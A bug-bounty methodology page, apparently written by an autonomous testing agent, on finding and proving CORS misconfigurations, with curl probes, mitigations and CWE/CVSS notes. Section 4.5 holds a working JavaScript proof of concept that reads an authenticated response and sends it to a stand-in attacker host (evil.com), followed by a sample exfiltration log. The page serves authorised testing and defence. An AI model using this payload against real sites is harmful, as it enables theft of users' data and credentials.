# CORS Misconfiguration Testing

**Category:** Web Application
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: ability to host a public HTML page for PoC (or use a code-paste service).
- Legal note: [Reference to program's authorized testing policy]

## 2. Overview
Cross-Origin Resource Sharing (CORS) misconfigurations allow an attacker's website to read sensitive responses from a victim's authenticated session on a target application. Common misconfigurations include reflecting the `Origin` header as the `Access-Control-Allow-Origin` value, setting a wildcard origin (`*`) with credentials enabled, and trusting null origins from sandboxed iframes. While CORS alone is not a vulnerability in the browser security model, combined with sensitive data in responses (API keys, CSRF tokens, PII), it enables full data exfiltration.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| curl | v7.68+ | `apt install curl` | [curl.se](https://curl.se) |
| Burp Suite | 2023.1+ | Download from site | [PortSwigger](https://portswigger.net/burp) |
| python3 | 3.8+ | `apt install python3` | [python.org](https://python.org) |

## 4. Step-by-Step Procedure

### 4.1 — Origin Reflection Check
Send a request with a custom Origin header:

```bash
curl -H "Origin: https://evil.com" -I https://target.com/api/sensitive
```

Check response for:
```
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
```

### 4.2 — Wildcard Origin + Credentials
```bash
curl -H "Origin: https://evil.com" -I https://target.com/api/sensitive
```

Find:
```
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```

**This is invalid per spec — browsers will block credentialed requests when ACAO is `*`. However, some browsers/implementations may mishandle it.**

### 4.3 — Null Origin Bypass
Origin: `null` is set by sandboxed iframes, data:, file: schemas.

```bash
curl -H "Origin: null" -I https://target.com/api/sensitive
```

If `Access-Control-Allow-Origin: null` is returned, an attacker can host:

```html
<iframe sandbox="allow-scripts allow-same-origin" src="data:text/html,<script>..."></iframe>
```

### 4.4 — Preflight Bypass
Test `OPTIONS` request:

```bash
curl -X OPTIONS -H "Origin: https://evil.com" -H "Access-Control-Request-Method: GET" -I https://target.com/api/sensitive
```

If any origin/method/header is reflected or overly permissive, the preflight check can be bypassed.

### 4.5 — CORS Exfiltration PoC (HTML/JS)
Create a page that the victim visits while authenticated to the target:

```html
<script>
async function exfil() {
  const response = await fetch('https://target.com/api/profile', {
    credentials: 'include'
  });
  const text = await response.text();
  fetch('https://evil.com/log?data=' + encodeURIComponent(text));
}
exfil();
</script>
```

If CORS is misconfigured, the response body is readable and sent to the attacker's server.

### 4.6 — SOP Bypass Chain
Assess whether CORS can be chained with other vulnerabilities:

1. **XSS + CORS:** XSS on any allowed origin → full API access on the target.
2. **Subdomain takeover:** If `*.target.com` is allowed and a subdomain is vulnerable to takeover, the attacker can serve the exfil script from the allowed origin.
3. **Wildcard with no credentials:** Still allows data exfiltration of non-sensitive (public) endpoints — check for leakage of unguessable tokens or user IDs.

> **Tip:** Always check for `Vary: Origin` header — if missing, caching may serve CORS responses to wrong origins. Use Burp's CORS scanner or manually test with both a benign and malicious Origin.

## 5. Verification & Validation
- Confirm the response includes `Access-Control-Allow-Origin` matching your supplied Origin.
- If `Access-Control-Allow-Credentials: true` is also present, the impact is higher (credentialed data exfil).
- For PoC, host a page on your domain (or use a pastebin with HTML rendering) and verify the data callback arrives.

**Sample output (redacted):**
```
GET /log?data={%22email%22:%22user@target.com%22,%22api_key%22:%22sk-abc123...%22,%22role%22:%22admin%22}
```

## 6. Impact Assessment
- **CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **CVSS v3.1:** 6.5 (Medium) for CORS alone; 8.1 (High) if chained with sensitive data exposure in response
- **Real-world consequences:** Theft of API keys, PII, session tokens, CSRF tokens; account takeover when combined with subdomain takeover or XSS.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Do not reflect the `Origin` header; use an allowlist of specific trusted origins; never set `Access-Control-Allow-Origin: *` with credentials.
- **Long-term:** Use strict origin validation; add `Vary: Origin` for caching; prefer SameSite cookies to prevent cross-origin stateful requests; restrict sensitive data to authenticated-only endpoints that don't need CORS.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-10 | Conditionally valid with chain — CORS-only findings require demonstrable data exfiltration or a chained attack |

## 9. References
[^1]: OWASP CORS — https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny
[^2]: PortSwigger CORS — https://portswigger.net/web-security/cors
[^3]: MDN CORS — https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
[^4]: SOP bypass via subdomain takeover and CORS — https://labs.detectify.com/2021/02/18/bypassing-cors-restrictions-with-subdomain-takeover/
